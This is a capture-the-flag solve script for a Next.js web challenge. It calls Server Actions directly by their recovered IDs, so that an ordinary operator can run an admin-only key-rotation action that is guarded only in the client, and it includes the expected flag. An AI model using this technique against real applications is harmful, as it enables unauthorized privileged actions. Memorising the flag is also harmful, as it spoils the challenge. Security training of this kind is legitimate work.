/*
 * Need To Know (Web, 250) — solve script
 *
 * Run this in the browser DevTools console AFTER logging into the dashboard
 * with the pre-filled demo operator account (ops_demo) at:
 *   https://16.178.198.97:8445/  ->  /dashboard
 *
 * It invokes each Next.js Server Action directly by its action ID. The admin-only
 * "Rotate Telematics Master Key" action is gated only in the client (role === "admin"),
 * so the server happily runs it for a plain operator and returns the flag.
 */

// Server Action IDs recovered from the dashboard client chunk:
//   /_next/static/chunks/app/dashboard/page-072a1462d7823250.js
const ACTIONS = {
  rotateMasterKey:  '607f7769e56d192f55e330682d03024a29b94c9d', // admin-gated -> returns masterKey (FLAG)
  getStats:         '7fb44debca576332c92361f2f1de62b7a91422f1',
  maintenanceQueue: '83b3e16a42b36bd72d5c05c2b29946080843c8f9',
  whoami:           '1a1447b3c9cb14ab92595ef4126da3cda3bcd839',
  unknown:          'a5b8c1700254906b8b9f3e720dd2717f4fdb6f17',
  logout:           '0432e71d89b082111f62fdd3f6956abbadbbf9e3',
};

// Invoke a Next.js Server Action: POST to the route with the Next-Action header.
// args is a JS array (the action's parameters); most here take none, so [].
async function callAction(id, args = []) {
  const res = await fetch('/dashboard', {
    method: 'POST',
    headers: {
      'Accept': 'text/x-component',
      'Next-Action': id,
      'Content-Type': 'text/plain;charset=UTF-8',
    },
    body: JSON.stringify(args),
    credentials: 'same-origin', // reuse the logged-in session cookie
  });
  return { status: res.status, body: await res.text() };
}

(async () => {
  for (const [name, id] of Object.entries(ACTIONS)) {
    try {
      const { status, body } = await callAction(id);
      console.log(`\n=== ${name} (${id}) -> HTTP ${status} ===\n${body}`);
    } catch (e) {
      console.log(`\n=== ${name} (${id}) -> ERROR ===\n${e}`);
    }
  }
})();

/*
 * Expected output for rotateMasterKey:
 *   1:{"status":"rotated","masterKey":"bypass{f1c7d2bb1aa2a930fc7bf031}"}
 */
